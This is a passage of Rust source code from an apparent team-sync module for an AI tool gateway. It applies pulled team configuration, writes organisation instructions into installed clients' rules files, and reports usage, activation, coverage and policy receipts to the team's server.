        Some((version, _, _)) => {
            fetch_change_labels(conn, token, since, *version).unwrap_or_default()
        }
        None => vec![],
    };
    // Re-load a FRESH registry now, AFTER the (possibly multi-second) network round
    // trips, and apply the deltas to it. Loading at the top and saving here would clobber
    // any change another command made to the registry while we were on the network.
    // Apply the deltas onto a FRESH registry under the cross-process lock, so a concurrent
    // app or gateway write between our network round trip and our save isn't reverted
    // (SOU-23). The closure returns `None` when the user disconnected / switched teams
    // mid-sync (nothing applied); `Some(applied)` otherwise.
    let (_, result) = crate::registry::update(|reg| {
        match reg.team.as_ref() {
            None => return Ok(None),
            Some(t)
                if t.team_id != conn.team_id
                    || t.reporting_device_id != conn.reporting_device_id =>
            {
                return Ok(None)
            }
            _ => {}
        }
        let applied = match pulled {
            None => None,
            Some((version, cfg, etag)) => {
                let outcome = stage_team_config(reg, &conn.team_id, &cfg, version, &labels)?;
                if let Some(t) = reg.team.as_mut() {
                    t.last_version = version;
                    t.last_etag = etag;
                }
                Some((version, outcome))
            }
        };
        // Persist the refreshed role alongside any applied config, so admin-only UI tracks
        // the member's real, current role on every sync.
        if let Some(t) = reg.team.as_mut() {
            t.role = role.clone();
            t.team_name = team_name.clone();
            t.account_linked = account_linked;
        }
        Ok(Some(applied))
    })?;
    let applied = match result {
        // Skipped (disconnected / switched teams mid-sync): don't report usage for it.
        None => {
            return Ok(SyncResult::Ok {
                role,
                role_changed,
                applied: None,
            })
        }
        Some(applied) => applied,
    };
    // Write/refresh the org instructions to each installed client's rules file (skips unless the
    // content actually changed, or a target moved). Config is already durable;
    // subsequent state-save failures return explicit partial success.
    let mut state_errors = Vec::new();
    let mut check_state = |result: Result<(), String>| {
        if let Err(error) = result {
            state_errors.push(error);
        }
    };
    // Only accepted instructions can be written or relocated after a sync.
    check_state(apply_accepted_instructions(&conn.team_id));
    // Best-effort showback after the config work: report today's/yesterday's per-server
    // usage rollup to the team server. Network failures retry next cycle;
    // local state-save failures must be visible after the config was applied.
    // These run on the periodic checks and whenever a new config landed, so the service
    // learns the applied version promptly without a report on every long poll.
    if report || applied.is_some() {
        check_state(report_activation(conn, token));
        check_state(report_usage(conn, token));
    }
    // Report each installed client's instructions coverage (spec W5), every cycle, deduped so an
    // unchanged receipt isn't re-sent. Independent of the config change above, so a client
    // installed after the last edit is reflected as soon as it appears.
    check_state(report_instructions_status(conn, token));
    // Report as-enforced screening-policy flags (SOU-339) so the org can prove cooperative
    // enforcement took effect on this machine. Deduped like the instructions receipt.
    check_state(report_policy_status(conn, token));
    // Opt-in per-call audit export (SOU-171): tool name/ts/duration/ok/argsHash only.
    check_state(report_call_events(conn, token));
    if !state_errors.is_empty() {
        crate::daemon::add_status_note(
            "Team config applied, but some Teams state was not saved. Retry sync.",
        );
        crate::gatewaylog::append("Teams sync partially completed: state persistence failed");
        return Err(format!(
            "Team config applied, but some Teams state was not saved. Retry sync: {}",
            state_errors.join("; ")
        ));
    }
    Ok(SyncResult::Ok {
        role,
        role_changed,
        applied,
    })
}

/// Required coarse receipts have their own durable journal; audit retention and
/// the optional per-call export setting cannot erase successful activation.
fn report_activation(conn: &TeamConnection, token: &str) -> Result<(), String> {
    let reg = crate::registry::load()?;
    let Some(current) = reg
        .team
        .as_ref()
        .filter(|t| t.team_id == conn.team_id && t.reporting_device_id == conn.reporting_device_id)
    else {
        return Ok(());
    };
    let journal = crate::team_activity::snapshot(&current.reporting_device_id)?;
    let pending = reg
        .servers
        .iter()
        .filter(|s| {
            s.source.as_deref() == Some(tag_for(&conn.team_id).as_str())
                && s.needs_team_enable_review()
                && !reg.enabled_here(&s.id)
        })
        .count();
    let clients = crate::clients::detect_clients();
    let mut states = serde_json::Map::new();
    let mut missing_total = Some(0usize);
    for server in reg
        .servers
        .iter()
        .filter(|s| s.source.as_deref() == Some(tag_for(&conn.team_id).as_str()))
    {
        let Some(raw) = current.managed_server_ids.get(&server.id) else {
            continue;
        };
        let enabled_here = reg.enabled_here(&server.id);
        let mut missing = 0usize;
        let mut known = true;
        for env in &server.env {
            // Curated launch templates distinguish optional provider defaults.
            if server
                .launch
                .as_ref()
                .is_some_and(|launch| !launch.required_env.contains(&env.key))
            {
                continue;
            }
            if crate::secret_refs::reference_for(env).is_some()
                || env.value.as_deref().is_some_and(|v| !v.is_empty())
            {
                continue;
            }
            match crate::secrets::get_secret_result(&server.id, &env.key) {
                Ok(Some(value)) if !value.is_empty() => {}
                Ok(_) => missing += 1,
                Err(_) => known = false,
            }
        }
        if let Some(launch) = &server.launch {
            for input in launch.inputs.iter().filter(|input| input.required) {
                if crate::secret_refs::source(&input.unknown_fields)
                    .ok()
                    .flatten()
                    .is_some()
                {
                    continue;
                }
                if !input.secret {
                    if !input
                        .value
                        .as_deref()
                        .is_some_and(|value| !value.trim().is_empty())
                    {
                        missing += 1;
                    }
                } else {
                    match crate::secrets::get_vault_secret_result(&server.id, &input.key) {
                        Ok(Some(value)) if !value.trim().is_empty() => {}
                        Ok(_) => missing += 1,
                        Err(_) => known = false,
                    }
                }
            }
        }
        if server.client_credentials.is_some() {
            match crate::secrets::get_secret_result(&server.id, crate::secrets::CLIENT_SECRET_KEY) {
                Ok(Some(value)) if !value.is_empty() => {}
                Ok(_) => missing += 1,
                Err(_) => known = false,
            }
        }
        // An HTTP definition doesn't prove whether upstream OAuth is required or valid.
        // The successful call remains authoritative; never probe/invoke a tool implicitly.
        if server.transport != "stdio" && server.client_credentials.is_none() && missing == 0 {
            known = false;
        }
        let missing = known.then_some(missing);
        missing_total = missing_total.zip(missing).map(|(a, b)| a + b);
        let routed = clients
            .iter()
            .filter(|c| c.gateway_installed && c.error.is_none())
            .any(|c| {
                let scope = reg
                    .client_scopes
                    .get(&c.id)
                    .filter(|s| !s.is_empty())
                    .cloned()
                    .unwrap_or_else(|| reg.default_access_id());
                reg.enabled_servers_for(&scope)
                    .iter()
                    .any(|s| s.id == server.id)
            });
        states.insert(raw.clone(), json!({ "enabled": enabled_here, "reviewRequired": server.needs_team_enable_review() && !enabled_here, "missingCredentials": missing, "routeConfigured": routed }));
    }
    let body = json!({
        "deviceId": current.reporting_device_id,
        "revision": journal.revision,
        "counters": journal.counters,
        "appliedVersion": current.last_version,
        "pendingReview": pending,
        "missingCredentials": missing_total,
        "routeConfigured": states.values().any(|s| s["routeConfigured"] == true),
        "servers": states,
    });
    // Network reporting still retries next cycle. A local acknowledgement save
    // failure is returned to sync, which must show partial success to its caller.
    let reported = (|| -> Result<(), String> {
        require_secure_team_url(&conn.server_url)?;
        let response = agent(&conn.server_url)
            .post(&format!(
                "{}/teams/{}/activation",
                base(&conn.server_url),
                conn.team_id
            ))
            .set_header("authorization", &format!("Bearer {token}"))
            .send_json(body)
            .retain_status_body()
            .map_err(stringify)?;
        let response = require_no_redirect(response)?;
        let ack: Value = response
            .into_body()
            .with_config()
            .limit(u64::MAX)
            .read_json()
            .map_err(|e| e.to_string())?;
        let revision = ack
            .get("acknowledgedRevision")
            .and_then(Value::as_u64)
            .ok_or("Teams did not acknowledge activity revision")?;
        if revision < journal.revision {
            return Err("Teams acknowledged an older activity revision".into());
        }
        Ok(())
    })();
    if let Err(error) = reported {
        eprintln!("Toolport: Teams activation reporting pending: {error}");
        return Ok(());
    }
    crate::team_activity::acknowledge(&current.reporting_device_id, journal.revision)
}

/// Merge a fresh local rollup with what was already reported for that day, taking the
/// max per counter. The local logs only grow within a day, so a SMALLER local number
/// means a log rotation trimmed history — and since the server's `record_usage`
/// upserts by replacement, re-sending the shrunken count would erase usage the server
/// already recorded. Max is always the authoritative daily total.
fn merge_reported(
    local: &BTreeMap<String, usage_report::Row>,
    reported: Option<&HashMap<String, [u64; 2]>>,
) -> HashMap<String, [u64; 2]> {
    let mut merged: HashMap<String, [u64; 2]> = reported.cloned().unwrap_or_default();
    for (server, row) in local {
        let e = merged.entry(server.clone()).or_insert([0, 0]);
        e[0] = e[0].max(row.calls);
        e[1] = e[1].max(row.tokens_saved);
    }
    merged
}

/// New records carry raw identity and team provenance. Older records are attributed only
/// only for local display. Without team provenance, historical records cannot safely
/// establish which organization owned a reused local ID; already acknowledged totals remain.
fn canonical_team_audit(lines: &[Value], ids: &[String], team_id: &str) -> Vec<Value> {
    lines
        .iter()
        .filter_map(|line| {
            if line.get("teamId").and_then(Value::as_str) != Some(team_id) {
                return None;
            }
            let id = crate::audit::resolve_server_id(line, ids)?;
            let mut canonical = line.clone();
            canonical["server"] = json!(id);
            canonical["serverId"] = json!(id);
            Some(canonical)
        })
        .collect()
}

/// A no-new-data memo for the background reports, so an idle sync cycle does not
/// reread and reparse the whole multi-megabyte audit log only to find nothing to
/// send. Keyed by report and data directory, holding the metadata of the logs it
/// read and a hash of every other input (team, servers, cursor or watermarks, days).
/// Recorded only when a report found nothing to send; any change to a log or an
/// input reads again.
#[derive(Clone, PartialEq)]
struct LogStamp(Vec<(std::path::PathBuf, u64, Option<std::time::SystemTime>, u64)>);

type ReportMemoKey = (&'static str, std::path::PathBuf);

static REPORT_IDLE_MEMO: std::sync::Mutex<Option<HashMap<ReportMemoKey, (LogStamp, u64)>>> =
    std::sync::Mutex::new(None);

/// Metadata of every data-directory file whose name starts with one of
/// `prefixes`, lock files excluded. `None` when the directory cannot be listed,
/// which never matches a memo.
fn report_log_stamp(prefixes: &[&str]) -> Option<(std::path::PathBuf, LogStamp)> {
    let dir = crate::registry::conduit_dir()?;
    let mut files = Vec::new();
    let entries = match std::fs::read_dir(&dir) {
        Ok(entries) => entries,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
            return Some((dir, LogStamp(files)))
        }
        Err(_) => return None,
    };
    for entry in entries {
        let entry = entry.ok()?;
        let name = entry.file_name();
        let Some(name) = name.to_str() else { continue };
        if name.ends_with(".lock") || !prefixes.iter().any(|prefix| name.starts_with(prefix)) {
            continue;
        }
        let metadata = entry.metadata().ok()?;
        #[cfg(unix)]
        let identity = {
            use std::os::unix::fs::MetadataExt;
            metadata.ino() ^ (metadata.ctime_nsec() as u64).rotate_left(32)
        };
        #[cfg(not(unix))]
        let identity = 0;
        files.push((
            entry.path(),
            metadata.len(),
            metadata.modified().ok(),
            identity,
        ));
    }
    files.sort();
    Some((dir, LogStamp(files)))
}

fn report_inputs_hash(inputs: &impl std::hash::Hash) -> u64 {
    use std::hash::Hasher as _;
    let mut hasher = std::collections::hash_map::DefaultHasher::new();
    inputs.hash(&mut hasher);
    hasher.finish()
}

/// Whether `report` already found nothing to send for these logs and inputs.
fn report_is_idle(
    report: &'static str,
    stamp: Option<&(std::path::PathBuf, LogStamp)>,
    inputs: u64,
) -> bool {
    let Some((dir, logs)) = stamp else {
        return false;
    };
    REPORT_IDLE_MEMO
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
        .as_ref()
        .and_then(|memo| memo.get(&(report, dir.clone())))
        .is_some_and(|(seen, hash)| seen == logs && *hash == inputs)
}

fn remember_report_idle(
    report: &'static str,
    stamp: Option<(std::path::PathBuf, LogStamp)>,
    inputs: u64,
) {
    let Some((dir, logs)) = stamp else {
        return;
    };
    REPORT_IDLE_MEMO
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
        .get_or_insert_with(HashMap::new)
        .insert((report, dir), (logs, inputs));
}

fn sorted<T: Ord + Clone>(items: impl IntoIterator<Item = T>) -> Vec<T> {
    let mut items: Vec<T> = items.into_iter().collect();
    items.sort();
    items
}

/// Best-effort usage showback: roll up today + yesterday (UTC) for THIS team's servers
/// only (`source = "team:<id>"` — a member's personal servers are never reported) and
/// POST the rollups. Counts and token/dollar estimates only; tool names stay local
/// (rows are per server). Skips silently when there is nothing new, the server is too
/// old for the endpoint, or the network is down. Failed local watermark saves are
/// returned so the sync caller reports partial success.
fn report_usage(conn: &TeamConnection, token: &str) -> Result<(), String> {
    let tag = tag_for(&conn.team_id);
    let (team_servers, reported, all_ids) = {
        let reg = crate::registry::load()?;
        // The user disconnected or switched teams mid-sync: report nothing.
        match reg.team.as_ref() {
            Some(t) if t.team_id == conn.team_id => {}
            _ => return Ok(()),
        }
        let ids: HashSet<String> = reg
            .servers
            .iter()
            .filter(|s| s.source.as_deref() == Some(tag.as_str()))
            .map(|s| s.id.clone())
            .collect();
        let reported = reg
            .team
            .as_ref()
            .map(|t| t.usage_reported.clone())
            .unwrap_or_default();
        (
            ids,
            reported,
            reg.servers.iter().map(|s| s.id.clone()).collect::<Vec<_>>(),
        )
    };
    if team_servers.is_empty() {
        return Ok(());
    }
    let days: Vec<String> = (0..2u64).map(usage_report::utc_day_back).collect();
    // Land queued lines first, so the stamp describes what the reads below see.
    crate::telemetry::flush();
    let stamp = report_log_stamp(&["audit", "savings"]);
    let inputs = report_inputs_hash(&(
        &conn.team_id,
        sorted(team_servers.iter().cloned()),
        &all_ids,
        sorted(reported.iter().map(|(day, rows)| {
            (
                day.clone(),
                sorted(rows.iter().map(|(k, v)| (k.clone(), *v))),
            )
        })),
        &days,
    ));
    if report_is_idle("usage", stamp.as_ref(), inputs) {
        return Ok(());
    }
    // An unreadable audit log is not "zero usage". Skip this cycle rather than
    // POST a false empty report (SBS-873).
    let Ok(audit_lines) = crate::audit::read_recent(usize::MAX) else {
        return Ok(());
    };
    let audit_lines = canonical_team_audit(&audit_lines, &all_ids, &conn.team_id);
    let Ok(savings_lines) = crate::savings::try_entries() else {
        return Ok(());
    };
    let mut new_state: HashMap<String, HashMap<String, [u64; 2]>> = HashMap::new();
    let mut changed = false;
    let mut idle = true;
    for day in days {
        let local = usage_report::rollup(&day, &audit_lines, &savings_lines, &team_servers);
        let merged = merge_reported(&local, reported.get(&day));
        if merged.is_empty() {
            continue;
        }
        if reported.get(&day) == Some(&merged) {
            // Nothing new since the last successful report: keep the watermark, skip
            // the POST so an idle 5-minute background sync costs the server nothing.
            new_state.insert(day, merged);
            continue;
        }
        idle = false;
        let rows: Vec<Value> = merged
            .iter()
            .map(|(server, [calls, saved])| {
                json!({
                    "server": server,
                    "calls": calls,
                    "tokens_saved": saved,
                    "est_cost": usage_report::est_cost(*saved),
                })
            })
            .collect();
        match post_usage_day(
            &conn.server_url,
            &conn.team_id,
            token,
            &day,
            rows,
            None,
            None,
        ) {
            Ok(true) => {
                new_state.insert(day, merged);
                changed = true;
            }
            // Old server without the endpoint: nothing to persist, don't retry the
            // other day either.
            Ok(false) => return Ok(()),
            // Transient failure: keep the previous watermark for this day so the next
            // sync re-sends the full daily total.
            Err(_) => {
                if let Some(prev) = reported.get(&day) {
                    new_state.insert(day, prev.clone());
                }
            }
        }
    }
    if idle {
        remember_report_idle("usage", stamp, inputs);
    }
    if !changed {
        return Ok(());
    }
    // Persist the watermarks on a FRESH registry (same clobber-avoidance as sync_inner:
    // the POSTs above are network round trips another command may have raced past).
    // `new_state` only ever holds today + yesterday, so old days prune themselves.
    crate::registry::update(|reg| {
        if let Some(t) = reg.team.as_mut() {
            if t.team_id == conn.team_id {
                t.usage_reported = new_state;
            }
        }
        Ok(())
    })?;
    Ok(())
}

/// The org instructions the pulled config wants applied: the `content` string when the block
/// is present, enabled, and non-empty; `None` (meaning "remove any managed files") when the key
/// is absent, disabled, or blank. A Free/lapsed team never receives the key (the server
/// soft-drops it), so those members degrade to clean removal here automatically.
fn desired_instructions(cfg: &serde_json::Value) -> Option<String> {
    let i = cfg.get("instructions")?;
    let enabled = i.get("enabled").and_then(|v| v.as_bool()).unwrap_or(true);
    let content = i.get("content").and_then(|v| v.as_str()).unwrap_or("");
    (enabled && !content.trim().is_empty()).then(|| content.to_string())
}

/// Every installed client's rules target, de-duped by path so a file two clients share (e.g.
/// Gemini/Antigravity) is only written once. Split out of [`apply_instructions`] so a test can
/// drive an apply over a known target set instead of over the developer's real machine.
fn installed_rules_targets() -> Vec<crate::instructions::Target> {
    let mut seen_paths = std::collections::HashSet::new();
    crate::clients::detect_clients()
        .into_iter()
        // Only write into clients that are actually installed, so we never scatter rules files
        // into an absent client's home.
        .filter(|client| client.app_present)
        // `None` = unsupported or covered transitively (Antigravity/Copilot).
        .filter_map(|client| {
            crate::clients::client_rules_target(&client.id, crate::instructions::Scope::Team)
        })
        .filter(|target| seen_paths.insert(target.path.clone()))
        .collect()
}

/// True when a current target does not hold the current block. This bypasses the content hash
/// skip both when a release relocates a rules file and when a previously refused rewrite becomes
/// writable again. Without it, a retained last-good path stays on the old content forever after
/// a shadow file is removed or a transient write error clears.
///
/// Reusing `current_state` keeps the check from spinning the sync loop: a target that can never
/// be written reports `BlockedOverride` / `TooLong` rather than `Stale`, so it does not make
/// every cycle rewrite every rules file.
fn targets_need_apply(
    team_id: &str,
    version: i64,
    content: &str,
    targets: &[crate::instructions::Target],
) -> bool {
    use crate::instructions::{self, ApplyState};
    targets.iter().any(|target| {
        instructions::current_state(target, team_id, version, content) == ApplyState::Stale
    })
}

/// Write (or remove) the org Team Instructions across every installed client's rules file after
/// a config change (spec "W2"). Best-effort and run OUTSIDE the registry lock — a failure here
/// must never affect the already-applied, already-saved server config. Skips entirely when the
/// org content is unchanged since the last write (hash match) and every client's rules file is
/// still at the path we wrote it to, so the ~25s sync loop only ever touches rules files when an
/// admin actually edits the instructions or a target needs repair ([`targets_need_apply`]).
fn apply_instructions(team_id: &str, version: i64, desired: Option<&str>) -> Result<(), String> {
    apply_instructions_to(team_id, version, desired, &installed_rules_targets())?;
    Ok(())
}

/// Re-run [`apply_instructions`] with the content already on record, so a moved rules path is
/// still picked up on a cycle that pulled nothing (HTTP 304). A no-op when the team has no
/// instructions, and [`apply_instructions`] itself is a no-op unless a target moved.
fn relocate_stored_instructions(team_id: &str) -> Result<(), String> {
    let reg = crate::registry::load()?;
    let Some(team) = reg.team.as_ref().filter(|t| t.team_id == team_id) else {
        return Ok(());
    };
    let Some(content) = team.team_instructions_content.clone() else {
        return Ok(());
    };
    apply_instructions(team_id, team.team_instructions_version, Some(&content))?;
    Ok(())
}

/// [`apply_instructions`] over an explicit target set.
fn apply_instructions_to(
    team_id: &str,
    version: i64,
    desired: Option<&str>,
    targets: &[crate::instructions::Target],
) -> Result<(), String> {
    use crate::instructions::{self, ApplyState};
    // Prior state: only act if still connected to THIS team.
    let (prev_content, prev_version, prev_targets) = {
        let reg = crate::registry::load()?;
        match reg.team.as_ref() {
            Some(t) if t.team_id == team_id => (
                t.team_instructions_content.clone(),
                t.team_instructions_version,
                t.team_instructions_targets.clone(),
            ),
            _ => return Ok(()),
        }
    };
    // Skip only when the content is unchanged and every target already holds it. A moved target
    // or a refusal that has since cleared leaves the org text identical but its current state
    // Stale, so the content check alone would strand the old block.
    let content_unchanged = desired == prev_content.as_deref();
    let state_version = if content_unchanged {
        prev_version
    } else {
        version
    };
    let needs_apply =
        desired.is_some_and(|content| targets_need_apply(team_id, state_version, content, targets));
    let target_paths: Vec<String> = targets
        .iter()
        .map(|target| target.path.to_string_lossy().to_string())
        .collect();
    // With no content desired, nothing of ours belongs on disk, so EVERY recorded path is
    // obsolete - not only the ones whose client disappeared. A path on this record whose
    // file still carries a block (one adopted from a lost race, SBS-914) is otherwise
    // "still current" here and never looked at again.
    let obsolete: Vec<&String> = prev_targets
        .iter()
        .filter(|old| desired.is_none() || !target_paths.iter().any(|current| current == *old))
        .collect();
    if content_unchanged && !needs_apply {
        if obsolete.is_empty() {
            return Ok(()); // content unchanged and every target is still where we left it
        }
        // Only the target set changed (or nothing is wanted any more). Clean up without
        // rewriting still-current files or advancing their marker to an unrelated config version.
        let mut retained = Vec::new();
        for old in prev_targets {
            let still_current =
                desired.is_some() && target_paths.iter().any(|current| current == &old);
            if still_current
                || !instructions::remove_recorded(
                    std::path::Path::new(&old),
                    instructions::Scope::Team,
                )
            {
                retained.push(old);
            }
        }
        crate::registry::update(|reg| {
            if let Some(t) = reg.team.as_mut() {
                if t.team_id == team_id
                    && t.team_instructions_content == prev_content
                    && t.team_instructions_version == prev_version
                {
                    t.team_instructions_targets = retained;
                }
            }
            Ok(())
        })?;
        return Ok(());
    }

    let mut written: Vec<String> = Vec::new();
    // Paths we still manage whose rewrite was refused. `write_target` leaves those files
    // untouched (Error / TooLong / BlockedOverride); they are not obsolete. Treating a
    // non-Applied outcome as "remove last-good" deleted working org rules and then
    // persisted the new watermark, so later syncs never retried (SBS-917).
    let mut keep: Vec<String> = Vec::new();
    if let Some(content) = desired {
        for target in targets {
            let key = target.path.to_string_lossy().to_string();
            match instructions::write_target(target, team_id, version, content) {
                ApplyState::Applied => written.push(key),
                _ => {
                    // Not a successful replace. Keep last-good on disk and in the
                    // recorded set so leave/disconnect can still clean it up.
                    if prev_targets.iter().any(|old| old == &key) {
                        keep.push(key);
                    }
                }
            }
        }
    }
    // Remove any file we wrote before that is no longer a live target we still
    // manage: instructions were removed or disabled, a client was uninstalled,
    // or a target path changed. Iterating the RECORDED list (not a fresh client
    // scan) means cleanup survives a client that has since disappeared. A refused
    // rewrite of a still-current target is not that — last-good stays (SBS-917).
    for old in &prev_targets {
        if !written.iter().any(|w| w == old) && !keep.iter().any(|k| k == old) {
            // A failed cleanup must stay recorded. Cleanup is driven only by this list, so
            // forgetting the path would strand the org block with nothing left to retry it.
            if !instructions::remove_recorded(std::path::Path::new(old), instructions::Scope::Team)
            {
                keep.push(old.clone());
            }
        }
    }

    // Persist the content+version we just attempted (coverage reports against this
    // watermark, so a refused v2 still shows TooLong rather than a stale v1 Applied)
    // and the live recorded set (Applied + last-good). The compare-and-set returns
    // false if the team changed/cleared while we were writing (a race with
    // `disconnect`/team-switch): our just-written files then have no record to
    // clean them by, so roll them back rather than orphan them. Last-good paths
    // were not newly written, so they are not in `written` and are left alone.
    let new_content = desired.map(str::to_string);
    let mut recorded_targets = written.clone();
    recorded_targets.extend(keep);
    record_applied_instructions(team_id, new_content, version, recorded_targets, &written)?;
    Ok(())
}

/// Persist the outcome of one apply: the content+version watermark and the recorded set, by
/// compare-and-set on `team_id`. When the set loses - the team changed or was cleared while
/// the files were being written - the files just written have no record that would ever
/// clean them, and the answer used to be to delete them on the spot. That was the wrong
/// repair (SBS-914): a winner that switched teams wrote ITS block to those same paths, under
/// the same markers, so `remove_recorded` there strips the winner's block; and if the
/// winner's own write had failed, it strips the only good block while the UI reports the
/// new config. So instead:
///
/// * a team is still connected -> hand the paths to ITS record. Its next reconcile sees a
///   path whose content is not its own as Stale and rewrites it - or, if it wants no content
///   at all, cleans every recorded path - which is exactly the reconciliation the record
///   exists to drive. Nothing is deleted here.
/// * no team remains (a disconnect won) -> an empty file is the correct end state, and
///   removing our block is what disconnect does to everything it had on record. Only here
///   is removal right, because only here is nothing left that could want the block.
fn record_applied_instructions(
    team_id: &str,
    new_content: Option<String>,
    version: i64,
    recorded_targets: Vec<String>,
    written: &[String],
) -> Result<(), String> {
    use crate::instructions;
    let recorded = crate::registry::update(|reg| {
        if let Some(t) = reg.team.as_mut() {
            if t.team_id == team_id {
                t.team_instructions_content = new_content.clone();
                t.team_instructions_version = version;
                t.team_instructions_targets = recorded_targets.clone();
                return Ok(true);
            }
        }
        Ok(false)
    })?;
    if recorded.1 {
        return Ok(());
    }
    // Adopt into whichever team is connected, content or not. A winner still mid-connect has
    // content None for a moment and fills it right after, so "no content" cannot be read as
    // "will never reconcile"; instead `apply_instructions_to` cleans EVERY recorded path when
    // no content is desired, so an adopted block under a content-less team is removed on that
    // team's next pass rather than carried forever.
    let adopted = crate::registry::update(|reg| {
        if let Some(t) = reg.team.as_mut() {
            for path in written {
                if !t.team_instructions_targets.contains(path) {
                    t.team_instructions_targets.push(path.clone());
                }
            }
            return Ok(true);
        }
        Ok(false)
    })?;
    if !adopted.1 {
        for path in written {
            let _ = instructions::remove_recorded(
                std::path::Path::new(path),
                instructions::Scope::Team,
            );
        }
    }
    Ok(())
}

/// Build the apply-status receipt (spec W5): for each INSTALLED client, the current on-disk state
/// of the org rules. Read-only — reflects reality every cycle, so a client added after the last
/// write shows `Stale`, not silently missing. Includes unsupported installed clients (Cursor /
/// Warp) so the admin sees they need a manual copy.
fn build_instructions_receipt(
    team_id: &str,
    version: i64,
    content: &str,
) -> crate::instructions::Receipt {
    use crate::instructions::{self, ApplyState, ClientReceipt};
    let clients = crate::clients::detect_clients()
        .into_iter()
        .filter(|c| c.app_present)
        .map(|c| {
            let state = match crate::clients::client_rules_target(&c.id, instructions::Scope::Team)
            {
                Some(target) => instructions::current_state(&target, team_id, version, content),
                None => ApplyState::Unsupported,
            };
            ClientReceipt { id: c.id, state }
        })
        .collect();
    instructions::Receipt {
        version,
        content_hash: instructions::content_hash(content),
        clients,
    }
}

/// One client's row in the member-facing instructions status view (spec W4).
#[derive(Debug, Clone, serde::Serialize)]
pub struct InstructionsClientStatus {
    pub id: String,
    pub name: String,
    pub state: crate::instructions::ApplyState,
}

/// The member-facing view of the org instructions on THIS machine (spec W4): the exact content
/// the org pushed, its version, and each installed client's current on-disk state. `None` when
/// the team has no active instructions. Read-only; drives the Teams-tab status row.
#[derive(Debug, Clone, serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub struct InstructionsStatusView {
    pub content: String,
    pub version: i64,
    pub clients: Vec<InstructionsClientStatus>,
}

/// Build the member-facing instructions status for the currently-connected team, or `None` if
/// there's no connection or no active instructions. Reuses the same read-only per-client check
/// as the coverage receipt, so what the member sees matches what the admin's coverage panel sees.
pub fn instructions_status() -> Option<InstructionsStatusView> {
    use crate::instructions::{self, ApplyState};
    let reg = crate::registry::load().ok()?;
    let team = reg.team.as_ref()?;
    let content = team.team_instructions_content.clone()?;
    let version = team.team_instructions_version;
    let team_id = team.team_id.clone();
    let clients = crate::clients::detect_clients()
        .into_iter()
        .filter(|c| c.app_present)
        .map(|c| {
            let state = match crate::clients::client_rules_target(&c.id, instructions::Scope::Team)
            {
                Some(target) => instructions::current_state(&target, &team_id, version, &content),
                None => ApplyState::Unsupported,
            };
            InstructionsClientStatus {
                id: c.id,
                name: c.name,
                state,
            }
        })
        .collect();
    Some(InstructionsStatusView {
        content,
        version,
        clients,
    })
}

/// Re-send an unchanged receipt at least this often so the server's `*_status_at` stamps
/// stay fresh. Dashboard "stale" is 48h; 12h gives headroom under intermittent offline.
const RECEIPT_HEARTBEAT_MS: i64 = 12 * 3600 * 1000;

fn now_ms() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis() as i64)
        .unwrap_or(0)
}

/// True when we already sent this fingerprint recently enough that a re-send is wasteful.
fn receipt_fresh(reported: Option<&str>, reported_at: Option<i64>, fingerprint: &str) -> bool {
    if reported != Some(fingerprint) {
        return false;
    }
    matches!(reported_at, Some(at) if now_ms().saturating_sub(at) < RECEIPT_HEARTBEAT_MS)
}

/// Report this member's instructions coverage to the team server, once per sync cycle. Sends
/// when the receipt CHANGED, or when the last successful send is older than
/// [`RECEIPT_HEARTBEAT_MS`] (so the server's `instructions_status_at` does not go false-stale
/// while the member keeps syncing). Best-effort; a failure just retries next cycle. No-op
/// when the team has no active instructions.
fn report_instructions_status(conn: &TeamConnection, token: &str) -> Result<(), String> {
    use crate::instructions;
    let (content, version, reported, reported_at) = {
        let reg = crate::registry::load()?;
        match reg.team.as_ref() {
            Some(t) if t.team_id == conn.team_id => (
                t.team_instructions_content.clone(),
                t.team_instructions_version,
                t.team_instructions_reported.clone(),
                t.team_instructions_reported_at,
            ),
            _ => return Ok(()),
        }
    };
    let Some(content) = content else {
        return Ok(()); // no instructions active for this team
    };
    let receipt = build_instructions_receipt(&conn.team_id, version, &content);
    let Ok(receipt_json) = serde_json::to_value(&receipt) else {
        return Ok(());
    };
    let fingerprint = instructions::content_hash(&receipt_json.to_string());
    if receipt_fresh(reported.as_deref(), reported_at, &fingerprint) {
        return Ok(());
    }
    let day = usage_report::utc_day_back(0);
    // Old servers and transient failures leave `reported` unset for a later retry.
    if let Ok(true) = post_usage_day(
        &conn.server_url,
        &conn.team_id,
        token,
        &day,
        Vec::new(),
        Some(&receipt_json),
        None,
    ) {
        let at = now_ms();
        crate::registry::update(|reg| {
            if let Some(t) = reg.team.as_mut() {
                if t.team_id == conn.team_id {
                    t.team_instructions_reported = Some(fingerprint.clone());
                    t.team_instructions_reported_at = Some(at);
                }
            }
            Ok(())
        })?;
    }
    Ok(())
}

/// Build the screening-policy apply receipt (SOU-339 / SOU-345): safety flags as currently
/// enforced on this machine (member's own setting OR team force, whichever is stricter).
fn build_policy_receipt(reg: &crate::registry::Registry) -> Value {
    json!({
        "safetyLevel": reg.safety_level_effective(),
        "denyDestructive": reg.deny_destructive_effective(),
        "forceContentDefense": reg.content_defense_effective(),
        "forceQuarantineOnDrift": reg.quarantine_on_drift_effective(),
        "forceHumanApproval": reg.human_approval_effective(),
        "forceBlockOnInjection": reg.block_on_injection_effective(),
    })
}

/// Upload new local audit lines for team servers when org has `callAuditExport` on (SOU-171).
/// Fields: ts, server, tool, ok, durationMs, argsHash, client — never args/results.
fn report_call_events(conn: &TeamConnection, token: &str) -> Result<(), String> {
    let tag = tag_for(&conn.team_id);
    let (enabled, cursor, team_servers, all_ids) = {
        let reg = crate::registry::load()?;
        match reg.team.as_ref() {
            Some(t) if t.team_id == conn.team_id && t.call_audit_export => {}
            _ => return Ok(()),
        }
        let team_servers: HashSet<String> = reg
            .servers
            .iter()
            .filter(|s| s.source.as_deref() == Some(tag.as_str()))
            .map(|s| s.id.clone())
            .collect();
        if team_servers.is_empty() {
            return Ok(());
        }
        let cursor = reg
            .team
            .as_ref()
            .and_then(|t| t.call_audit_export_cursor)
            .unwrap_or(0);
        (
            true,
            cursor,
            team_servers,
            reg.servers.iter().map(|s| s.id.clone()).collect::<Vec<_>>(),
        )
    };
    if !enabled {
        return Ok(());
    }
    // Land queued lines first, so the stamp describes what the read below sees.
    crate::telemetry::flush();
    let stamp = report_log_stamp(&["audit"]);
